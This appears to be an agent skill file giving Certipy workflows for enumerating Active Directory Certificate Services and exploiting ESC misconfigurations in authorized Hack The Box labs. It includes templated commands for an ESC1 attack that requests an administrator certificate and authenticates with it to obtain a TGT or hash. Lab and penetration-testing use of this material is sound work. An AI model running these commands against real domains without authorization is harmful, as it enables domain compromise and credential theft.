---
name: Certipy
description: Certipy workflows for AD CS enumeration and ESC abuse in authorized HTB environments.
metadata:
  category: tool
---

# Certipy

## Purpose
Enumerate AD Certificate Services and identify/exploit ESC misconfigurations.

## Enumerate
```bash
certipy find -u <user>@<domain.htb> -p '<pass>' -dc-ip <DC-IP> -vulnerable -stdout
certipy find -u <user>@<domain.htb> -p '<pass>' -dc-ip <DC-IP> -enabled -json -output certipy
```

## Common follow-ups (examples, ESC-dependent)
```bash
# ESC1 example (template allows SAN)
certipy req -u <user>@<domain.htb> -p '<pass>' -dc-ip <DC-IP> -ca <CA-NAME> -template <TEMPLATE> -upn administrator@<domain.htb>
certipy auth -pfx administrator.pfx -dc-ip <DC-IP>
```

## Decision triggers
- Vulnerable template/CA -> map to ESC number and prerequisites.
- Issued cert -> authenticate to obtain TGT/hash as per certipy output.

## Safety
- Use only in authorized HTB domain.
- Record exact template/CA names and evidence.

## Output
Vulnerable ESC findings, commands, resulting identity proof.
